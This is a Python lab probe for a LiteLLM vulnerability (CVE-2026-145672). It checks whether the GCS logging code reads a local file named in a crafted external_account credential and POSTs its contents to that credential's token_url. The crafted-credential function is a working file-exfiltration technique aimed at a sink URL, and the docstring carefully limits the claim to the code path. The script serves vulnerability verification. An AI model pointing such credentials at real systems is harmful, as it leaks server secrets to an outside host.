#!/usr/bin/env python3
"""CVE-2026-145672 -- code-path probe for the GCS service-account file read.

**This is not a network reproduction.** Read that sentence before quoting any
result from it.

The advisory describes an unauthenticated caller reaching this code through an
LLM route on a proxy with an Enterprise licence. Two facts measured on this host
block the network form:

  * `GCSBucketLogger.__init__` raises "GCS Bucket logging is a premium feature"
    unless `premium_user is True`, and `premium_user` comes from a signed
    licence or a call to license.litellm.ai. An unlicensed proxy never builds
    the logger, so the callback route cannot be switched on to test it.
  * `gcs_path_service_account` is in `_request_blocked_callback_params` and is
    stripped from the request body and every client metadata slot before the
    proxy reaches the callback code.

So what this script measures is the layer below both: given the params that
name a file, does this build open that file and POST its contents to the
credential's `token_url`? It runs inside the vendor image, against the vendor's
own module, and the verdict is the sink's bytes -- not an exception message.

What a result here does and does not license:

  * 0 with the sink receiving the canary: the vulnerable code path is real in
    this build. It does NOT show a request can reach it.
  * 1 with an empty sink on the fixed build: the fix removed the file read from
    the path. It does NOT show a request was ever able to reach it either.

Exit: 0 the file's contents reached the sink, 1 they did not, 2 inconclusive.
"""

import argparse
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

CVE = "CVE-2026-145672"

READ = 0
NOT_READ = 1
INCONCLUSIVE = 2

VERDICT_CODES = {"read": READ, "not_read": NOT_READ, "inconclusive": INCONCLUSIVE}

CANARY = "FILE-READ-CANARY-4b7e1"


def sink_listing(sink_url, timeout):
    try:
        with urllib.request.urlopen(sink_url.rstrip("/") + "/captured",
                                    timeout=timeout) as r:
            return json.loads(r.read()), None
    except (urllib.error.URLError, TimeoutError, OSError, ValueError) as e:
        return None, "%s: %s" % (type(e).__name__, e)


def build_credential(sink_url, canary_path):
    """The service-account document the vulnerable code would be handed.

    `external_account` + `credential_source.file` is the shape google-auth reads
    a local file from. Its `token_url` is where the file goes.
    """
    return {
        "type": "external_account",
        "audience": ("//iam.googleapis.com/projects/1/locations/global/"
                     "workloadIdentityPools/p/providers/x"),
        "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
        "token_url": sink_url.rstrip("/") + "/token",
        "credential_source": {"file": canary_path},
    }


def run(args):
    rows = []

    def add(check, observed, expected, ok):
        rows.append({"check": check, "observed": observed,
                     "expected": expected, "ok": bool(ok)})

    before, err = sink_listing(args.sink_url, args.timeout)
    if err is not None:
        add("the sink is reachable", err[:100], "a JSON listing", False)
        return rows, "inconclusive"
    add("the sink is reachable", "%d request(s) so far" % len(before),
        "a JSON listing", True)

    sa_path = "/tmp/lab-sa-672.json"
    with open(sa_path, "w") as f:
        json.dump(build_credential(args.sink_url, args.canary_path), f)
    with open(args.canary_path, "w") as f:
        f.write("LAB_SECRET_CANARY=%s\n" % CANARY)

    # The control names the same path but in a document with no
    # `credential_source.file`, so nothing in it asks google-auth to read a file.
    # If the canary still reaches the sink, the sink traffic is not attributable
    # to the file-read path and no row below means anything.
    control_path = "/tmp/lab-sa-672-control.json"
    with open(control_path, "w") as f:
        json.dump({
            "type": "external_account",
            "audience": ("//iam.googleapis.com/projects/1/locations/global/"
                         "workloadIdentityPools/p/providers/x"),
            "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
            "token_url": args.sink_url.rstrip("/") + "/token",
            # A URL-backed source, not a file. Same struct, no local read.
            "credential_source": {"url": args.sink_url.rstrip("/") + "/bogus"},
        }, f)

    # The two imports happen after the files exist so a failure to import is
    # reported as "wrong image" rather than as a read that did not happen.
    try:
        from litellm.integrations.gcs_bucket.gcs_bucket_base import GCSBucketBase
        from litellm.types.utils import StandardCallbackDynamicParams
    except ImportError as e:
        add("the target image ships the vulnerable module", str(e)[:100],
            "importable", False)
        return rows, "inconclusive"
    add("the target image ships the vulnerable module", "importable", "importable", True)

    import asyncio

    outcome = {}

    async def call(path, label):
        logger = GCSBucketBase(bucket_name="lab-bucket")
        params = StandardCallbackDynamicParams(
            gcs_bucket_name="lab-bucket",
            gcs_path_service_account=path,
        )
        try:
            await logger.get_gcs_logging_config(
                kwargs={"standard_callback_dynamic_params": params})
            outcome[label] = "returned normally"
        except Exception as e:
            outcome[label] = type(e).__name__

    asyncio.run(call(control_path, "control"))
    control_after, _ = sink_listing(args.sink_url, args.timeout)
    control_new = (control_after or [])[len(before):]
    control_clean = CANARY not in urllib.parse.unquote(json.dumps(control_new))
    add("the control credential reads no file",
        "HTTP call %s, %d new request(s), canary absent=%s"
        % (outcome.get("control", "?"), len(control_new), control_clean),
        "canary absent", control_clean)
    if not control_clean:
        return rows, "inconclusive"

    before_payload = len(control_after or [])
    asyncio.run(call(sa_path, "payload"))
    add("the vulnerable function is called with a file path",
        outcome.get("payload", "?"), "any outcome", True)

    after, _ = sink_listing(args.sink_url, args.timeout)
    new = (after or [])[before_payload:]
    blob = urllib.parse.unquote(json.dumps(new))
    found = CANARY in blob
    add("the file's contents reach the target the credential names",
        "found in %d new request(s)" % len(new) if found
        else "not found in %d new request(s)" % len(new),
        CANARY, found)

    if found:
        return rows, "read"
    # A build that refuses before opening the file is the fixed behaviour. A
    # build that reaches the file and fails later would have put bytes on the
    # wire first, so an empty sink here is a real negative, not a missing
    # measurement -- provided the sink was reachable, which was row one.
    return rows, "not_read"


def emit(rows, verdict, args):
    code = VERDICT_CODES[verdict]
    if args.json:
        print(json.dumps({"cve": CVE, "verdict_code": code,
                          "scope": "code path, not a network request",
                          "checks": rows}, indent=2))
        return
    print("%s -- GCS service-account file read, CODE PATH ONLY" % CVE)
    print("sink %s   canary %s\n" % (args.sink_url, args.canary_path))
    print("This measures whether the build reads a file the vulnerable params")
    print("name. It does NOT show a request can reach those params.\n")
    width = max(len(r["check"]) for r in rows) + 2
    for r in rows:
        print("  %-*s %-46s %-24s %s" % (width, r["check"], r["observed"][:46],
                                          r["expected"][:24], "OK" if r["ok"] else "FAIL"))
    print()
    print("RESULT %d %s" % (code, {0: "READ", 1: "NOT_READ",
                                   2: "INCONCLUSIVE"}[code]))


def main():
    p = argparse.ArgumentParser()
    # -u/--url is the sink rather than a proxy: this probe has no proxy to aim
    # at. The flag name is kept because the repo's contract requires one, and a
    # reader deserves to see the target named rather than inferred.
    p.add_argument("-u", "--url", "--sink-url", dest="sink_url", required=True,
                   help="base URL of the lab's token-endpoint sink, as THIS "
                        "process reaches it")
    p.add_argument("--canary-path", default="/tmp/lab-secret.env",
                   help="the file the credential's credential_source.file will name")
    p.add_argument("--sink-url-unused", default=None, help=argparse.SUPPRESS)
    p.add_argument("--timeout", type=float, default=20.0)
    p.add_argument("--expect", required=True, choices=("read", "not_read"))
    p.add_argument("--json", action="store_true")
    args = p.parse_args()

    rows, verdict = run(args)
    emit(rows, verdict, args)

    if verdict == "read":
        code = READ
    elif verdict == "not_read":
        code = NOT_READ
    else:
        code = INCONCLUSIVE

    expected = READ if args.expect == "read" else NOT_READ
    if code != expected:
        print("\nNOTE: --expect %s predicted %d, measured %d."
              % (args.expect, expected, code))
    return code


if __name__ == "__main__":
    sys.exit(main())
